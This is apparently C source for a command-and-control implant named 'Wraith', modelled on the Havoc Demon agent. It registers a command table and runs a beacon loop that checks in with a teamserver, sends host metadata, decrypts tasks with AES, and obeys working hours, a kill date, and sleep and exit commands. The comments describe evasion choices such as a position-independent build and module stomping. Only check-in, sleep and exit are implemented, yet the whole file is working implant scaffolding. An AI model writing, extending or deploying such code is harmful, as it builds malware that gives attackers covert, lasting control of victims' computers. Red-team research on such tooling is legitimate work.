#include <Wraith.h>

/*!
 *  the task table. the dispatcher walks it and calls the first entry
 *  matching the command id. every id that is not in here gets skipped
 *  which is exactly what we want: the wraith has no capabilities.
 *
 *  filled at runtime by CommandsInit into the heap instance. a static
 *  initializer would bake absolute function pointers into the image
 *  which kills the flat pic build, and a static table would need a
 *  writable image which a module stomp can not give us.
 *
 *  to add one: implement the handler, give it an id that the teamserver
 *  knows (see pkg/agent/commands.go) and register it in CommandsInit.
 */
VOID CommandsInit( VOID )
{
    UINT32 i = 0;

    Instance->Commands[ i ].ID       = DEMON_COMMAND_CHECKIN;
    Instance->Commands[ i ].Function = CommandCheckin;
    i++;

    Instance->Commands[ i ].ID       = DEMON_COMMAND_SLEEP;
    Instance->Commands[ i ].Function = CommandSleep;
    i++;

    Instance->Commands[ i ].ID       = DEMON_EXIT;
    Instance->Commands[ i ].Function = CommandExit;
    i++;

    /* the rest stays zero. the NULL function is the end marker */
}

VOID CommandDispatcher( VOID )
{
    PARSER   Parser         = { 0 };
    PVOID    DataBuffer     = { 0 };
    SIZE_T   DataBufferSize = 0;
    PARSER   TaskParser     = { 0 };
    PVOID    TaskBuffer     = { 0 };
    UINT32   TaskBufferSize = 0;
    UINT32   CommandID      = 0;
    UINT32   RequestID      = 0;

    do {
        if ( ! Instance->Session.Connected ) {
            break;
        }

        WraithSleep();

        // simply sleep until we reach working hours or hit the kill date
        if ( ! InWorkingHours() ) {
            continue;
        }

        if ( ReachedKillDate() ) {
            CommandExit( NULL );
        }

        /* send everything we queued up and ask for new tasks */
        PRINTF( "asking for jobs\n" )
        if ( ! PackageTransmitAll( &DataBuffer, &DataBufferSize ) ) {
            PUTS( "TransportSend: Failed" )
            break;
        }
        PRINTF( "got response: %p size %d\n", DataBuffer, ( INT ) DataBufferSize )

        if ( DataBuffer && DataBufferSize > 0 ) {
            ParserNew( &Parser, DataBuffer, DataBufferSize );

            do {
                CommandID  = ParserGetInt32( &Parser );
                RequestID  = ParserGetInt32( &Parser );
                TaskBuffer = ParserGetBytes( &Parser, &TaskBufferSize );

                Instance->CurrentRequestID = RequestID;

                if ( CommandID != DEMON_COMMAND_NO_JOB )
                {
                    if ( TaskBufferSize != 0 ) {
                        ParserNew( &TaskParser, TaskBuffer, TaskBufferSize );
                        ParserDecrypt( &TaskParser, Instance->Config.AES.Key, Instance->Config.AES.IV );
                    }

                    for ( UINT32 i = 0 ;; i++ ) {
                        if ( Instance->Commands[ i ].Function == NULL ) {
                            break;
                        }

                        if ( Instance->Commands[ i ].ID == CommandID ) {
                            Instance->Commands[ i ].Function( &TaskParser );
                            break;
                        }
                    }
                }
            } while ( Parser.Length > 12 );

            MemZero( DataBuffer, DataBufferSize );
            Instance->Win32.LocalFree( DataBuffer );
            DataBuffer = NULL;

            ParserDestroy( &Parser );
            ParserDestroy( &TaskParser );
        }
    } while ( TRUE );

    Instance->Session.Connected = FALSE;
}

VOID CommandCheckin( PPARSER Parser )
{
    PPACKAGE Package = NULL;

    Package = PackageCreate( DEMON_COMMAND_CHECKIN );

    WraithMetaData( &Package, FALSE );

    PackageTransmit( Package );
}

VOID CommandSleep( PPARSER Parser )
{
    PPACKAGE Package = PackageCreate( DEMON_COMMAND_SLEEP );

    Instance->Config.Sleeping = ParserGetInt32( Parser );
    Instance->Config.Jitter   = ParserGetInt32( Parser );

    PackageAddInt32( Package, Instance->Config.Sleeping );
    PackageAddInt32( Package, Instance->Config.Jitter );
    PackageTransmit( Package );
}

VOID CommandExit( PPARSER Parser )
{
    UINT32   ExitMethod = 1;
    PPACKAGE Package    = NULL;

    if ( Parser ) {
        Package    = PackageCreate( DEMON_EXIT );
        ExitMethod = ParserGetInt32( Parser );

        PackageAddInt32( Package, ExitMethod );
        PackageTransmit( Package );
        PackageTransmitAll( NULL, NULL );
    }

    /* no forged context, no rop. just leave */
    if ( ExitMethod == 2 ) {
        Instance->Win32.RtlExitUserProcess( 0 );
    }

    Instance->Win32.RtlExitUserThread( 0 );
}
